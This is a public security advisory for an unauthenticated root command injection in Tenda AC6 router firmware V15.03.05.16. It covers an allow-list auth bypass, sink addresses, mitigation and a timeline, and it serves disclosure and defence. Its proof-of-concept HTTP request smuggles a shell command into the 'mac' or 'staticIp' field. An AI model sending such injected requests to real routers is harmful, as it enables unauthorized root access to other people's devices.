# Tenda AC6 — Unauthenticated Command Injection via `fast_setting_internet_set` (WAN configuration)

| Field | Value |
|---|---|
| **Product** | Tenda AC6 (AC1200 wireless router) |
| **Firmware** | V15.03.05.16 (`US_AC6V1.0BR_V15.03.05.16_multi_TD01`) |
| **Platform** | MIPS32 little-endian, uClibc |
| **Vulnerability class** | CWE-78 — Improper Neutralization of Special Elements used in an OS Command |
| **Related weakness** | CWE-306 — Missing Authentication for Critical Function (URL-prefix allow-list bypass) |
| **CVSS v3.1** | `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **8.8 (High)** |
| **Authentication required** | None |
| **Attack vector** | Adjacent network (LAN management interface, HTTP) |
| **Impact** | Arbitrary command execution as **root** (httpd context) |
| **Status** | Confirmed (dynamic: `execve("/bin/sh","-c",...)` captured, marker file created) |
| **CVE ID** | *Requested — VulDB submission pending* |
| **Disclosure** | Public advisory (this repository) |

> **Scope note.** The vendor `httpd` was executed in a QEMU MIPS user-mode chroot with
> the firmware's own libraries. No physical device and no third-party host was used.

---

## 0. Repository layout

| Path | Content |
|---|---|
| `README.md` | This advisory |
| `poc/verify_wan_cmdi.py` | Sends the control and the injected `fast_setting_internet_set` requests |
| `evidence/transcript.txt` | Control/trigger excerpts, `execve` capture and marker check |

---

## 1. Summary

`/goform/fast_setting_internet_set` is reachable **without a session cookie**. The
`R7WebsSecurityHandler` allow-list compares only the first 20 characters of the URL
against `/goform/fast_setting` and returns "allowed" before the cookie/session check
(`strncmp(url, "/goform/fast_setting", 20)`; the branch at `0x2f1a8` jumps to the
"return 0" path at `0x2f260`). A request to any path beginning with that prefix is
therefore processed unauthenticated; a control request to
`/goform/getWanParameters` still returns `302`, which shows the bypass is specific to
the prefix.

The handler writes attacker-controlled `mac` / `staticIp` values into the WAN
configuration without validating MAC or IP syntax, and the WAN bring-up helpers build
shell commands with them:

- `multiWAN` MAC helper: `sprintf(buf, "ifconfig %s hw ether %s", ifname, mac)` →
  `doSystemCmd` → `system()`.
- static IP path: `ifconfig %s  %s netmask %s` → `doSystemCmd` → `system()`.

`doSystemCmd` (libcommon `0x45ac`) formats the command and calls `system()`, i.e.
`/bin/sh -c`. The httpd process runs as root inside the firmware chroot.

## 2. Affected components

| Item | Value |
|---|---|
| Firmware image SHA-256 | `3c0168ba8ab89397314f59ae3fc108e25e30d941f7b93c83392e204280c7a8fc` |
| Handler | `form_fast_setting_internet_set` (`0x66598`) |
| Sinks | `multiWAN` MAC helper (`0x1024c`), `tpi_static_start` (`0x10714`) |
| Auth hook | `R7WebsSecurityHandler` (`0x2ee9c`) |

## 3. Proof of concept

```http
POST /goform/fast_setting_internet_set HTTP/1.1
Host: <device>
Content-Type: application/x-www-form-urlencoded
Content-Length: <n>

netWanType=0&cloneType=2&mac=1;touch /tmp/ac6-wan-marker;
```

The `static` variant uses `netWanType=1&staticIp=1;touch /tmp/ac6-wan-marker;&mask=255.255.255.0&gateway=...&dns1=...&dns2=...`.

- Control: legal MAC / IP values → `200`, only a well-formed `ifconfig` line is
  generated, marker absent.
- Trigger: injected values → `200`, `execve("/bin/sh", {"sh","-c","...ifconfig ..."})`
  captured under `qemu -strace`, marker file created.

## 4. Impact

- Unauthenticated command execution as root in the httpd context.
- Read files, change configuration, start/stop services, write persistence locations.
- No reverse shell or persistence was established; a full RCE chain is not claimed.

## 5. Mitigation

- Restrict the management interface to a trusted LAN.
- Vendor fix pending: validate `mac` / `staticIp` (strict syntax, no shell
  metacharacters) before building `ifconfig` commands, and move the
  `/goform/fast_setting` prefix behind the session check.

## 6. Evidence and limitations

- Dynamic: control and trigger runs shared the same emulated `httpd` and network
  namespace; `qemu -strace` captured `execve("/bin/sh", ...)`; marker file verified.
- Not exercised: physical hardware, WAN-side reachability, kernel/driver paths,
  persistence across reboot.

## 7. Timeline

- 2026-11-30 — reproduced in local emulation.
- 2026-12-01 — public advisory.

## 8. Credit

Liu Puzhennan (@qwq-nm), Chen Hui.

## 9. License

MIT — see `LICENSE`.

## Figures

Official vendor / product / version pages (captured 2026-11-30, screenshots keep the browser address bar and page title):

![Figure 1](evidence/vendor-01-product-page.png)

*Figure 1 — Tenda official site: AC6 product/support page.*

![Figure 2](evidence/vendor-02-firmware-v15.03.05.16.png)

*Figure 2 — Tenda AC6 V1.0 support page listing firmware V15.03.05.16.*

![Figure 3](evidence/vendor-03-firmware-detail.png)

*Figure 3 — Tenda firmware detail page: V15.03.05.16.*

![Figure 4](evidence/vendor-04-download-name.png)

*Figure 4 — Tenda download page: firmware file name US_AC6V1.0BR_V15.03.05.16_multi_TD01.*
